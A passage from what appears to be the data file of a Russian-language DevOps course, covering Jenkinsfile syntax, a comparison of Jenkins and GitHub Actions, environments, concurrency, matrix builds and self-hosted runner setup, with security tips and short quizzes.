                  text: 'Практика, приближающая Jenkins к hosted-CI: numExecutors: 0 на controller, агенты — эфемерные Pod-ы (Kubernetes plugin) или одноразовые VM, Jenkinsfile только в SCM с обязательным review, а плагины обновляются по расписанию с прогоном smoke-пайплайна. Groovy-песочница (script-security) и in-process script approval — не бюрократия, а единственный барьер между PR и RCE на controller.',
                },
              ],
            },
            {
              id: 'cd-l18-s2',
              title: 'Declarative Jenkinsfile',
              type: 'theory',
              blocks: [
                {
                  type: 'mermaid',
                  caption: 'Стадии типичного Jenkins-пайплайна',
                  code: 'graph LR\n    Checkout["Checkout"] --> Lint["Lint"]\n    Lint --> Test["Test"]\n    Test --> Build["Build Docker"]\n    Build --> Push["Push registry"]\n    Push --> Deploy["Deploy"]\n    Deploy --> Smoke["Smoke"]\n    Lint -.->|"fail"| Stop["Pipeline failed"]\n    Test -.->|"fail"| Stop',
                },
                {
                  type: 'code',
                  lang: 'groovy',
                  caption: 'Jenkinsfile (declarative)',
                  code: 'pipeline {\n    agent any\n\n    environment {\n        REGISTRY = "ghcr.io/myorg"\n        IMAGE = "myorg/myapp"\n    }\n\n    options {\n        timeout(time: 30, unit: \'MINUTES\')\n        buildDiscarder(logRotator(numToKeepStr: \'10\'))\n        disableConcurrentBuilds()\n    }\n\n    stages {\n        stage(\'Checkout\') {\n            steps { checkout scm }\n        }\n\n        stage(\'Lint\') {\n            agent { docker \'python:3.12-slim\' }\n            steps {\n                sh \'pip install ruff\'\n                sh \'ruff check .\'\n            }\n        }\n\n        stage(\'Test\') {\n            agent { docker \'python:3.12-slim\' }\n            steps {\n                sh \'pip install -r requirements-dev.txt\'\n                sh \'pytest --junitxml=report.xml --cov=src\'\n            }\n            post {\n                always {\n                    junit \'report.xml\'\n                }\n            }\n        }\n\n        stage(\'Build Docker\') {\n            steps {\n                script {\n                    def image = docker.build("${REGISTRY}/${IMAGE}:${env.BUILD_NUMBER}")\n                    docker.withRegistry("https://ghcr.io", "ghcr-credentials") {\n                        image.push()\n                        image.push("latest")\n                    }\n                }\n            }\n        }\n\n        stage(\'Deploy\') {\n            when { branch \'main\' }\n            steps {\n                sh "kubectl set image deployment/app app=${REGISTRY}/${IMAGE}:${env.BUILD_NUMBER}"\n            }\n        }\n    }\n\n    post {\n        success { echo \'Pipeline succeeded\' }\n        failure { echo \'Pipeline failed — check logs\' }\n        always { cleanWs() }\n    }\n}',
                },
                {
                  type: 'list',
                  items: [
                    'agent any — где запускать (любой доступный агент); agent { docker ... } — внутри контейнера',
                    'stages → stage → steps — иерархия',
                    'options — таймауты, ротация сборок, запрет параллельных',
                    'environment — переменные окружения',
                    'when { branch } — условия запуска',
                    'post { always } — cleanup, уведомления, junit-отчёты',
                  ],
                },
                { type: 'note', text: 'Declarative pipeline (с pipeline {}) — современный синтаксис, проще и безопаснее. Scripted pipeline (просто node {}) — старый, гибкий, но легче сломать. В 2025 для новых проектов — только declarative.' },
                {
                  type: 'p',
                  text: 'Declarative pipeline — фиксированная структура: pipeline { agent ... stages { stage { steps { ... } } } post { ... } }. Всё, что не вписывается в декларативные директивы, уходит в script { } — и именно там возвращается старый scripted-синтаксис, с его гибкостью и рисками. agent none на верхнем уровне плюс agent в стадии позволяет не занимать executor, пока стадия ждёт одобрения или выполняется на другом узле.',
                },
                {
                  type: 'code',
                  caption: 'Declarative Jenkinsfile: параллельные стадии, when, input, post',
                  lang: 'groovy',
                  code: 'pipeline {\n    agent none\n\n    options {\n        timestamps()\n        timeout(time: 30, unit: \'MINUTES\')\n        buildDiscarder(logRotator(numToKeepStr: \'20\', artifactNumToKeepStr: \'5\'))\n        disableConcurrentBuilds()\n        parallelsAlwaysFailFast()\n    }\n\n    environment {\n        REGISTRY = \'ghcr.io/myorg\'\n        IMAGE    = \'myorg/app\'\n    }\n\n    stages {\n        stage(\'Lint\') {\n            agent { docker { image \'python:3.12-slim\'; reuseNode true } }\n            steps { sh \'pip install ruff && ruff check .\' }\n        }\n\n        stage(\'Test\') {\n            agent { docker \'python:3.12-slim\' }\n            when { changeset \'**/*.py\' }\n            steps {\n                sh \'pip install -r requirements-dev.txt\'\n                sh \'pytest --junitxml=report.xml\'\n            }\n            post { always { junit \'report.xml\' } }\n        }\n\n        stage(\'Build and push\') {\n            agent { label \'docker\' }\n            when { branch \'main\' }\n            steps {\n                sh \'docker build -t $REGISTRY/$IMAGE:$BUILD_NUMBER .\'\n                withCredentials([usernamePassword(\n                    credentialsId: \'ghcr\',\n                    usernameVariable: \'USER\',\n                    passwordVariable: \'PASS\')]) {\n                    sh \'echo "$PASS" | docker login ghcr.io -u "$USER" --password-stdin\'\n                    sh \'docker push $REGISTRY/$IMAGE:$BUILD_NUMBER\'\n                }\n            }\n        }\n\n        stage(\'Deploy prod\') {\n            agent { label \'deploy\' }\n            when { branch \'main\' }\n            input {\n                message \'Деплой в prod?\'\n                ok \'Да\'\n                submitter \'release-managers\'\n            }\n            steps {\n                sh \'kubectl set image deploy/app app=$REGISTRY/$IMAGE:$BUILD_NUMBER\'\n            }\n        }\n    }\n\n    post {\n        always  { cleanWs() }\n        failure { mail to: \'devops@example.com\', subject: "FAILED: ${env.JOB_NAME} #${env.BUILD_NUMBER}" }\n    }\n}',
                },
                {
                  type: 'table',
                  caption: 'Директивы и их подводные камни',
                  head: ['Директива', 'Что задаёт', 'Подводный камень'],
                  rows: [
                    ['agent', 'any / label / docker / kubernetes / none', 'agent none + steps без агента — ошибка конфигурации'],
                    ['options', 'timeout, retry, timestamps, buildDiscarder', 'на стадии доступен только ограниченный набор'],
                    ['when', 'branch, changeset, environment, expression', 'beforeAgent true экономит запуск агента'],
                    ['post', 'always / success / failure / unstable / cleanup', 'cleanWs() только в always, иначе workspace растёт'],
                    ['parallel / matrix', 'параллельные стадии и оси', 'parallelsAlwaysFailFast() не отменяет уже стартовавшие ветки мгновенно'],
                    ['input', 'ручное одобрение и submitter', 'без timeout ждёт бесконечно'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Groovy-инъекция: sh "deploy ${params.VERSION}" подставляет значение в команду, и кавычка в параметре ломает синтаксис или добавляет свою команду. Передавайте через environment/withEnv и используйте одинарные кавычки: sh \'deploy "$VERSION"\'. И не лечите flaky-тесты через retry(3) в шаге: это прячет нестабильность, а не убирает её — нужен quarantine-набор, junit-история и отдельный job, помечающий тест нестабильным.',
                },
              ],
            },
            {
              id: 'cd-l18-s3',
              title: 'Jenkins vs GitHub Actions',
              type: 'theory',
              blocks: [
                {
                  type: 'table',
                  caption: 'Когда что',
                  head: ['Критерий', 'Jenkins', 'GitHub Actions'],
                  rows: [
                    ['Хостинг', 'Только self-hosted', 'Managed (hosted) или self-hosted'],
                    ['Стоимость', 'Бесплатно (но нужен сервер + админ)', 'Бесплатно для public, платно для private'],
                    ['Плагины', '1800+ (всё, что угодно)', 'Marketplace (проще)'],
                    ['Язык конфига', 'Groovy (Jenkinsfile)', 'YAML'],
                    ['Порог входа', 'Высокий (админ + Groovy)', 'Низкий (YAML как в других CI)'],
                    ['Безопасность', 'На вас (патчи, доступы)', 'Managed (обновляется GitHub)'],
                    ['Когда', 'Enterprise, закрытый контур, on-prem', 'Open Source, стартапы, облако'],
                  ],
                },
                { type: 'note', text: 'GitHub Actions выигрывает в простоте, Jenkins — в гибкости и независимости от облака. В РФ — часто Jenkins или GitLab CI (self-hosted, работают без интернета).' },
                {
                  type: 'table',
                  caption: 'Три CI рядом',
                  head: ['Критерий', 'Jenkins', 'GitLab CI', 'GitHub Actions'],
                  rows: [
                    ['Хостинг', 'только self-hosted', 'SaaS или self-managed', 'SaaS или self-hosted runners'],
                    ['Конфиг', 'Groovy (Jenkinsfile)', 'YAML (.gitlab-ci.yml)', 'YAML (workflows)'],
                    ['Пайплайн', 'stage / parallel / matrix', 'stages + needs (DAG)', 'jobs + needs + matrix'],
                    ['Секреты', 'credentials + withCredentials', 'masked/protected variables, Vault', 'secrets + environments + OIDC'],
                    ['Раннеры', 'агенты SSH/inbound/K8s', 'runners shell/docker/k8s', 'hosted / self-hosted / ARC'],
                    ['Экосистема', '1800+ плагинов', 'CI-компоненты и include', 'Marketplace + reusable workflows'],
                    ['Стоимость', 'железо + администрирование', 'подписка или минуты', 'минуты и квоты'],
                    ['Изоляция job', 'на вас: workspace и агенты', 'runners, ephemeral опционально', 'эфемерные VM / ARC'],
                  ],
                },
                {
                  type: 'p',
                  text: 'TCO: у Jenkins нет лицензии, но есть стоимость владения — обновления, плагины, агенты, дежурство. У SaaS-CI нет серверов, но есть минуты и зависимость от вендора. Для закрытого контура GitLab CI (self-managed) часто дешевле Jenkins по совокупности: один продукт вместо Git + CI + registry + secrets, и один набор обновлений. GitHub Actions выигрывает там, где код уже в GitHub и важна скорость старта, а не максимальная кастомизация.',
                },
                {
                  type: 'note',
                  text: 'Ответ на собеседовании: инструмент выбирают по ограничениям — где код, где секреты, есть ли интернет, кто дежурит. Jenkins — когда нужен полный контроль и on-prem; GitLab CI — когда Git уже в GitLab; GitHub Actions — когда код в GitHub. Добавьте миграционный план: новые репозитории в новый CI, legacy-job оборачиваются в Jenkinsfile и переносятся по одному, а не переписываются разом.',
                },
              ],
            },
            {
              id: 'cd-l18-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Что из перечисленного — преимущества Jenkins?',
                options: [
                  { id: 'a', text: 'Полностью self-hosted: работает в закрытом контуре без интернета' },
                  { id: 'b', text: 'Низкий порог входа (YAML как в GitHub Actions)' },
                  { id: 'c', text: '1800+ плагинов под любые задачи' },
                  { id: 'd', text: 'Бесплатен' },
                ],
                correct: ['a', 'c', 'd'],
                explanation: 'Jenkins: self-hosted, плагины, бесплатен. Но порог входа высокий — YAML (b) не про Jenkins, там Groovy (Jenkinsfile). Это его слабое место.',
              },
            },
            {
              id: 'cd-l18-s5',
              title: 'Проверь себя: Jenkinsfile',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте элемент Jenkinsfile и его роль',
                pairs: [
                  { left: 'agent', right: 'Где запускать (runner / docker-образ)' },
                  { left: 'stages', right: 'Последовательные стадии pipeline' },
                  { left: 'when { branch }', right: 'Условие запуска (например, только main)' },
                  { left: 'post { always }', right: 'Cleanup и уведомления в конце' },
                ],
                explanation:
                  'agent — runner. stages — стадии. when — условие. post — финализация (cleanup, уведомления, junit). Ещё важны: environment (переменные), options (timeout, retry), steps (команды). На собеседовании DevOps спросят «что такое Jenkinsfile?» — это ответ.',
              },
            },
          ],
        },
      ],
    },

    // ─────────────────────────────────────────────
    // m3 — GitHub Actions глубоко (новый)
    // ─────────────────────────────────────────────
    {
      id: 'cd-b-m3',
      title: 'GitHub Actions глубоко',
      lessons: [
        {
          id: 'cd-l9',
          title: 'Environments, concurrency, matrix',
          minutes: 30,
          steps: [
            {
              id: 'cd-l9-s1',
              title: 'Environments: dev, staging, prod',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'В GitHub Actions есть понятие environment — окружение деплоя. Оно позволяет задать свои секреты (например, STAGING_URL и PROD_URL), правила защиты (ручное одобрение, ветки, с которых можно деплоить) и историю деплоев.' },
                {
                  type: 'mermaid',
                  caption: 'Environments и promotion',
                  code: 'graph LR\n    PR["PR"] --> Dev["dev<br/>(auto)"]\n    Dev -->|"merge main"| Staging["staging<br/>(auto)"]\n    Staging -->|"approve"| Prod["prod<br/>(manual)"]\n    Prod -.->|"rollback"| Staging',
                },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Деплой через environment',
                  code: 'jobs:\n  deploy-staging:\n    runs-on: ubuntu-latest\n    environment:\n      name: staging\n      url: https://staging.example.com\n    steps:\n      - run: ./deploy.sh\n        env:\n          API_URL: ${{ secrets.STAGING_API_URL }}\n\n  deploy-prod:\n    needs: deploy-staging\n    runs-on: ubuntu-latest\n    environment:\n      name: production\n      url: https://example.com\n    steps:\n      - run: ./deploy.sh\n        env:\n          API_URL: ${{ secrets.PROD_API_URL }}\n\n# В GitHub UI → Settings → Environments → production\n# → Required reviewers: 2 человека\n# → Wait timer: 5 минут\n# → Deployment branches: только main',
                },
                {
                  type: 'list',
                  items: [
                    'environment.name — имя окружения (dev / staging / production)',
                    'environment.url — ссылка на живой URL (отображается в PR)',
                    'Секреты различаются по environment (STAGING_API_URL ≠ PROD_API_URL)',
                    'Required reviewers — деплой в prod ждёт одобрения',
                    'Deployment branches — ограничивает, с какой ветки можно деплоить',
                    'История деплоев — в UI видно, кто и когда',
                  ],
                },
                {
                  type: 'p',
                  text: 'Environment — это предусловие запуска job, а не инфраструктура. GitHub проверяет protection rules до того, как job получит runner: пока одобрение не выдано, job висит в статусе Waiting, environment-секреты не подставляются, а запись о деплое не начинается. Правил четыре типа: required reviewers (до 6 человек или команд, с опцией prevent self-review), wait timer (до 30 суток), политика веток и тегов (deployment branches), а также custom rules от GitHub Apps. Одобрение живёт 30 дней, после чего деплой отменяется сам. Environment ничего не разворачивает: он лишь разрешает или запрещает job, у которого стоит поле environment.',
                },
                {
                  type: 'table',
                  caption: 'Три уровня секретов: кто кого перекрывает',
                  head: ['Где задан', 'Кто получает', 'Приоритет', 'Fork-PR'],
                  rows: [
                    ['Organization', 'выбранные репозитории или все', 'низший', 'нет'],
                    ['Repository', 'все job-ы репозитория', 'средний', 'нет (кроме pull_request_target)'],
                    ['Environment', 'только job с environment, после одобрения', 'высший', 'нет'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Prod без статических ключей: OIDC вместо AWS_ACCESS_KEY_ID',
                  lang: 'yaml',
                  code: 'jobs:\n  deploy-prod:\n    runs-on: ubuntu-latest\n    environment: production          # гейт: ревьюеры, ветка main, wait timer\n    permissions:\n      contents: read\n      id-token: write                # единственное, что нужно для OIDC\n    steps:\n      - uses: actions/checkout@v4\n      - uses: aws-actions/configure-aws-credentials@v4\n        with:\n          role-to-assume: arn:aws:iam::123456789012:role/gha-prod\n          aws-region: eu-central-1\n          # role session name виден в CloudTrail — положите туда run_id\n          role-session-name: gha-${{ github.run_id }}\n      - run: ./deploy.sh\n\n# В trust policy роли:\n# "Condition": { "StringEquals": {\n#   "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",\n#   "token.actions.githubusercontent.com:sub": "repo:myorg/myrepo:environment:production"\n# }}',
                },
                {
                  type: 'note',
                  text: 'OIDC-токен живёт минуты и не хранится в секретах, но сам по себе доступа не даёт: права определяет trust policy роли. Привязка sub к environment — ключевая: без неё любой workflow репозитория сможет взять прод-роль. И не ссылайтесь на environment-секрет в env на уровне workflow: job без environment его просто не увидит, а ошибка будет выглядеть как пустая переменная, а не как отказ в доступе.',
                },
              ],
            },
            {
              id: 'cd-l9-s2',
              title: 'Concurrency: не запускать одновременно',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Если разработчик сделал 5 пушей подряд в одну ветку — по умолчанию GitHub запустит 5 workflow параллельно. Это тратит минуты и иногда приводит к гонкам (два деплоя одновременно). Решение — concurrency.' },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Concurrency: одна группа — один прогон',
                  code: 'name: CI\non: [push, pull_request]\n\nconcurrency:\n  group: ${{ github.workflow }}-${{ github.ref }}\n  cancel-in-progress: true\n\n# Что происходит:\n# 1. Push A → workflow #1 стартует\n# 2. Push B в ту же ветку → workflow #1 ОТМЕНЯЕТСЯ, стартует #2\n# 3. Push C → #2 отменяется, стартует #3\n# Итог: работает только последний push, экономятся минуты',
                },
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Concurrency для деплоя',
                  code: 'jobs:\n  deploy:\n    runs-on: ubuntu-latest\n    concurrency:\n      group: deploy-production    # глобально на весь репозиторий\n      cancel-in-progress: false   # деплой НЕ отменять: дать завершиться\n    steps: [...]',
                },
                { type: 'note', text: 'Правило: для CI — cancel-in-progress: true (не жалко отменить). Для деплоя — false (не отменять в середине). Группа должна быть уникальной на то, что нужно сериализовать.' },
                {
                  type: 'p',
                  text: 'Concurrency — это слот, а не очередь. В одной группе одновременно выполняется максимум один прогон и максимум один ждёт; если приходит третий, ожидавший отменяется, даже когда cancel-in-progress равен false. Именно поэтому concurrency защищает от гонок, но не гарантирует порядок из пяти пушей. Группа сравнивается без учёта регистра и не выходит за пределы репозитория. На уровне workflow в выражении группы доступны github, inputs и vars; на уровне job добавляются needs, strategy и matrix.',
                },
                {
                  type: 'code',
                  caption: 'Группа по ветке-источнику: PR не мешают друг другу',
                  lang: 'yaml',
                  code: 'name: checks\non:\n  pull_request:\n  push:\n    branches: [main]\n\nconcurrency:\n  # head_ref задан только для PR; на push берём ref_name\n  group: ci-${{ github.workflow }}-${{ github.head_ref || github.ref_name }}\n  # PR можно отменять, push в main — нет\n  cancel-in-progress: ${{ github.event_name == \'pull_request\' }}\n\njobs:\n  deploy:\n    if: github.ref == \'refs/heads/main\'\n    runs-on: ubuntu-latest\n    concurrency:\n      group: deploy-production\n      cancel-in-progress: false   # дождаться текущего деплоя\n    steps:\n      - run: ./deploy.sh',
                },
                {
                  type: 'list',
                  items: [
                    'Для PR группируйте по github.head_ref: у pull_request github.ref равен refs/pull/<N>/merge, и все пуши в один PR попадут в одну группу, а разные PR — в разные.',
                    'Деплой в окружение: group: deploy-<env>, cancel-in-progress: false. Ждать будет только один прогон — при трёх пушах подряд два деплоя потеряются, а не выстроятся.',
                    'Миграции БД сериализуйте отдельной группой и не полагайтесь на concurrency как на распределённый лок: нужен advisory lock в самой БД.',
                    'Монорепо: group с именем сервиса из matrix, иначе сборка сервиса A отменяет сборку сервиса B.',
                    'Никогда не включайте github.run_id или github.sha в group: группа станет уникальной, и сериализации не будет вообще.',
                    'Ночные сборки выносите в отдельную группу, иначе они будут отменять PR-проверки той же ветки.',
                  ],
                },
                {
                  type: 'note',
                  text: 'Частая ошибка — ждать от concurrency гарантии «последний пуш обязательно доедет до деплоя». Нет: отменяется и ожидающий прогон. Если нужна строгая последовательность релизов, добавьте environment с required reviewer или job, который берёт внешний lock; concurrency оставьте для экономии минут и защиты от одновременного деплоя.',
                },
              ],
            },
            {
              id: 'cd-l9-s3',
              title: 'Matrix: include, exclude, fail-fast',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: 'Продвинутая матрица',
                  code: 'jobs:\n  test:\n    strategy:\n      fail-fast: false          # одна упала — остальные продолжают\n      max-parallel: 4           # не больше 4 одновременно\n      matrix:\n        os: [ubuntu-latest, windows-latest, macos-latest]\n        python: ["3.11", "3.12"]\n        exclude:\n          - os: windows-latest\n            python: "3.11"\n        include:\n          - os: ubuntu-latest\n            python: "3.13-dev"\n            experimental: true\n    runs-on: ${{ matrix.os }}\n    continue-on-error: ${{ matrix.experimental || false }}\n    steps: [...]',
                },
                {
                  type: 'list',
                  items: [
                    'Оси (os × python) дают декартово произведение: 3 × 2 = 6 job-ов',
                    'exclude убирает конкретные комбинации (например, windows + 3.11)',
                    'include добавляет комбинации, которых нет в произведении',
                    'max-parallel — ограничение параллельных job-ов (для платных минут)',
                    'continue-on-error: ${{ matrix.experimental }} — экспериментальные не валят pipeline',
                    'fail-fast: false — увидеть все падения сразу, а не только первое',
                  ],
                },
                { type: 'note', text: 'На собеседовании: «Как протестировать на 3 ОС × 3 версиях Python, но не запускать 9 job-ов, если Windows + 3.11 не поддерживается?» — ответ: matrix с exclude.' },
                {
                  type: 'p',
                  text: 'Матрица — декартово произведение осей, и один workflow-run может породить не больше 256 job-ов. include ведёт себя не как «добавить строку в конец»: каждый объект из include пытается влиться в каждую существующую комбинацию, и это получается, только если его ключи не перезаписывают значения исходных осей. Если перезаписывают — создаётся новая комбинация. exclude применяется к произведению до include, поэтому комбинацию можно удалить и тут же вернуть её другой через include.',
                },
                {
                  type: 'table',
                  caption: 'Семантика include на примере осей os × python',
                  head: ['include-объект', 'Что происходит', 'Итог'],
                  rows: [
                    ['{ experimental: true }', 'ключа нет в осях, конфликта нет', 'свойство добавлено ко всем комбинациям'],
                    ['{ os: windows-latest, experimental: true }', 'os совпадает с осью, experimental — новый ключ', 'свойство добавлено только к комбинациям с windows'],
                    ['{ os: ubuntu-latest, python: "3.13-dev" }', 'оба ключа перезаписывают оси', 'создаётся новая комбинация'],
                    ['exclude: { os: windows-latest, python: "3.11" }', 'удаление из произведения', 'job для этой пары не создаётся'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Динамическая матрица из job-а plan (шардирование тестов)',
                  lang: 'yaml',
                  code: 'jobs:\n  plan:\n    runs-on: ubuntu-latest\n    outputs:\n      matrix: ${{ steps.set.outputs.matrix }}\n    steps:\n      - id: set\n        run: |\n          echo \'matrix={"shard":[1,2,3,4],"python":["3.11","3.12"]}\' >> "$GITHUB_OUTPUT"\n\n  test:\n    needs: plan\n    strategy:\n      fail-fast: false\n      max-parallel: 4\n      matrix: ${{ fromJSON(needs.plan.outputs.matrix) }}\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: pytest -k "shard_${{ matrix.shard }}" --junitxml=report.xml\n      - uses: actions/upload-artifact@v4\n        with:\n          name: junit-${{ matrix.python }}-${{ matrix.shard }}\n          path: report.xml',
                },
                {
                  type: 'note',
                  text: 'Практика: имена артефактов обязаны быть уникальными (upload-artifact v4 падает на дубле), поэтому добавляйте в имя оси матрицы. fail-fast по умолчанию true — вы увидите только первое падение; для диагностики ставьте false. Для экспериментальных комбинаций используйте continue-on-error: ${{ matrix.experimental }}, иначе один 3.13-dev заблокирует merge. И помните про цену: 6 комбинаций по 10 минут — это 60 минут квоты, а не 10.',
                },
              ],
            },
            {
              id: 'cd-l9-s4',
              title: 'Проверь себя: concurrency',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Зачем нужен `concurrency` в GitHub Actions?',
                options: [
                  { id: 'a', text: 'Ускоряет отдельный job' },
                  { id: 'b', text: 'Отменяет предыдущий прогон при новом пуше в ту же группу (экономит минуты, избегает гонок)' },
                  { id: 'c', text: 'Разрешает параллельные деплои в prod' },
                  { id: 'd', text: 'Заменяет environments' },
                ],
                correct: ['b'],
                explanation: 'Concurrency группирует прогоны. cancel-in-progress: true отменяет старый при новом push — не тратит минуты на устаревший код. Для деплоя ставят false, чтобы не отменить в середине.',
              },
            },
            {
              id: 'cd-l9-s5',
              title: 'Проверь себя: environments',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Что даёт GitHub Environment для деплоя?',
                options: [
                  { id: 'a', text: 'Свои секреты (STAGING_API_URL ≠ PROD_API_URL)' },
                  { id: 'b', text: 'Required reviewers — ручное одобрение перед деплоем' },
                  { id: 'c', text: 'Deployment branches — только с main можно деплоить в prod' },
                  { id: 'd', text: 'Автоматический rollback при падении' },
                ],
                correct: ['a', 'b', 'c'],
                explanation:
                  'Environment даёт: свои секреты (a), required reviewers (b), ограничение по веткам (c) и историю деплоев. Автоматический rollback (d) — нет: для отката нужен отдельный workflow или стратегия (blue-green, canary).',
              },
            },
          ],
        },
        {
          id: 'cd-l10',
          title: 'Self-hosted runners и кэш на масштабе',
          minutes: 30,
          steps: [
            {
              id: 'cd-l10-s1',
              title: 'Когда нужны self-hosted runners',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'GitHub-hosted runners — это VPS, которые GitHub поднимает на время job-а. Мощные, но с лимитами: 4 CPU / 16 GB RAM / 14 GB диск, лимит минут в месяц (2000 бесплатных для private). Self-hosted — ваш собственный сервер, который GitHub использует для запуска workflow.' },
                {
                  type: 'list',
                  items: [
                    'GPU / ML-задачи: нужен T4/A100, у hosted нет',
                    'Приватная сеть: доступ к внутренним БД/сервисам, которых нет в интернете',
                    'Большие кэши: десятки GB pip/npm/playwright — на hosted не влезет',
                    'Дорогие минуты: если превышаете лимит, self-hosted дешевле',
                    'Специфичное ПО: проприетарные компиляторы, лицензии',
                    'Долгие тесты: hosted ограничен 6 часами на job, self-hosted — без лимита',
                  ],
                },
                {
                  type: 'mermaid',
                  caption: 'Self-hosted runner: как устроено',
                  code: 'graph LR\n    GH["GitHub<br/>(workflow queue)"] -->|"1. poll"| Runner["Runner daemon<br/>(на вашем сервере)"]\n    Runner -->|"2. get job"| Job["Job execution<br/>(в изолированном workspace)"]\n    Job -->|"3. run steps"| Steps["Steps<br/>(build, test, deploy)"]\n    Steps -->|"4. report"| GH\n    Runner -.->|"privileged access"| Private["Внутренняя сеть<br/>(БД, API, K8s)"]',
                },
                {
                  type: 'p',
                  text: 'Self-hosted runner — это не «сервер вместо облака», а процесс actions-runner, который сам опрашивает очередь GitHub по HTTPS и запускает job в локальном workspace. Ему нужен только исходящий доступ на 443 к github.com, api.github.com, *.actions.githubusercontent.com, objects.githubusercontent.com и codeload.github.com — входящие порты не открываются. Отсюда главное отличие: hosted-раннер живёт в публичной сети и видит только интернет, а self-hosted может доставать внутренние БД, registry и Kubernetes API, которых снаружи нет.',
                },
                {
                  type: 'table',
                  caption: 'Что реально различается',
                  head: ['Критерий', 'Hosted (ubuntu-latest)', 'Self-hosted'],
                  rows: [
                    ['Железо', '4 vCPU / 16 ГБ для public, 2 vCPU / 7 ГБ для private, 14 ГБ SSD; larger runners до 64 vCPU', 'любое, включая GPU'],
                    ['Сеть', 'публичный интернет', 'приватные сервисы, внутренний registry'],
                    ['Диск', 'чистый на каждый job', 'ваш: кэши переживают job, но и мусор тоже'],
                    ['Лимит job', '6 часов, timeout по умолчанию 360 минут', 'ограничен только вашим CI'],
                    ['Обновления', 'GitHub', 'вы: ОС, docker, runner, патчи безопасности'],
                    ['Изоляция', 'эфемерная VM', 'на вас: общий workspace, секреты, сеть'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Кэш — отдельная причина уходить на self-hosted, но не та, о которой часто думают. У сервиса кэша GitHub 10 ГБ на репозиторий: записи, не использованные 7 дней, вытесняются, а при переполнении удаляются самые старые. Переход на self-hosted этого не отменяет: actions/cache по-прежнему ходит в сервис GitHub. Настоящий локальный кэш делают иначе — buildx с cache-to type=local, смонтированный volume для pip/npm, собственный registry. Именно поэтому «десятки гигабайт pip-кэша» на hosted не влезают: упирается не диск, а лимит кэш-сервиса.',
                },
                {
                  type: 'list',
                  items: [
                    'Labels — единственный способ выбрать раннер: runs-on: [self-hosted, linux, x64, gpu] требует совпадения всех меток, а не любой из них.',
                    'Runner groups ограничивают, какие репозитории организации могут использовать раннеры; для публичных репозиториев группа должна быть закрыта.',
                    'Self-hosted не ускоряет job сам по себе: если узкое место — тесты, быстрее станет только более мощный CPU или шардирование.',
                    'Один раннер на разные уровни доверия (PR из форков и прод-деплой) — это дыра; разделяйте пулы и сети.',
                  ],
                },
              ],
            },
            {
              id: 'cd-l10-s2',
              title: 'Установка и безопасность',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Установка runner (Linux)',
                  code: '# В GitHub: Settings → Actions → Runners → New self-hosted runner\n# Скопировать команды из UI:\n\nmkdir actions-runner && cd actions-runner\ncurl -o actions-runner-linux-x64-2.319.1.tar.gz -L https://github.com/actions/runner/releases/download/v2.319.1/actions-runner-linux-x64-2.319.1.tar.gz\ntar xzf ./actions-runner-linux-x64-2.319.1.tar.gz\n\n# Регистрация (токен из GitHub UI)\n./config.sh --url https://github.com/myorg/myrepo --token ABC123...\n\n# Запуск как сервис\nsudo ./svc.sh install\nsudo ./svc.sh start',
                },
                { type: 'note', text: '⚠️ ГЛАВНОЕ ПРАВИЛО: никогда не запускать self-hosted runner на публичном репозитории. Любой, кто сделает fork и PR, получит код-выполнение на вашем сервере (потенциально — доступ к внутренней сети). Только private-репозитории с доверенными контрибьюторами.' },
                {
                  type: 'list',
                  items: [
                    'Отдельный пользователь ОС (не root) для runner',
                    'Изолированный workspace (не пересекается с prod)',
                    'Не давать runner доступ к prod-секретам без необходимости',
                    'Ephemeral runners — создаются на один job и удаляются',
                    'Network segmentation: runner в отдельном VLAN',
                  ],
                },
                {
                  type: 'p',
                  text: 'Регистрация раннера делается одноразовым токеном (живёт час) либо PAT; токен даёт право зарегистрировать раннер в репозитории, организации или enterprise. Метки задаются при config.sh и в UI, а --runnergroup помещает раннер в группу. Дальше начинается эксплуатация: отдельный пользователь ОС, каталог вне домашних директорий, service-юнит и запрет на sudo. Раннер не должен уметь ставить системные пакеты — всё, что нужно job-у, ставится в workspace или приходит из контейнера.',
                },
                {
                  type: 'code',
                  caption: 'Установка с метками и группы + минимальное ужесточение systemd',
                  lang: 'bash',
                  code: 'mkdir -p /opt/actions-runner && cd /opt/actions-runner\ncurl -fsSLO https://github.com/actions/runner/releases/download/v2.319.1/actions-runner-linux-x64-2.319.1.tar.gz\ntar xzf actions-runner-linux-x64-2.319.1.tar.gz\n\nuseradd -m -s /bin/bash runner\n./config.sh --unattended --replace \\\n  --url https://github.com/myorg/myrepo \\\n  --token "$RUNNER_TOKEN" \\\n  --labels gpu,a100 \\\n  --runnergroup ci-gpu \\\n  --work /var/lib/actions-runner/_work\n\nsudo ./svc.sh install runner\nsudo ./svc.sh start\n\n# drop-in для юнита actions.runner.myorg-myrepo.gpu-01.service\nsudo systemctl edit actions.runner.myorg-myrepo.gpu-01\n# [Service]\n# NoNewPrivileges=true\n# ProtectSystem=strict\n# PrivateTmp=true\n# ReadWritePaths=/var/lib/actions-runner',
                },
                {
                  type: 'list',
                  items: [
                    'pull_request_target опасен в связке с checkout головы PR: job получает секреты и write-токен базового репозитория, а выполняет код атакующего. Для форков — pull_request и permissions: contents: read.',
                    'Пиньте сторонние actions по полному commit SHA: тег @v3 можно перетегировать на другой коммит без вашего участия.',
                    'GITHUB_TOKEN по умолчанию нередко write (зависит от настроек репозитория и организации): ставьте permissions: contents: read на уровне workflow и повышайте точечно в нужном job.',
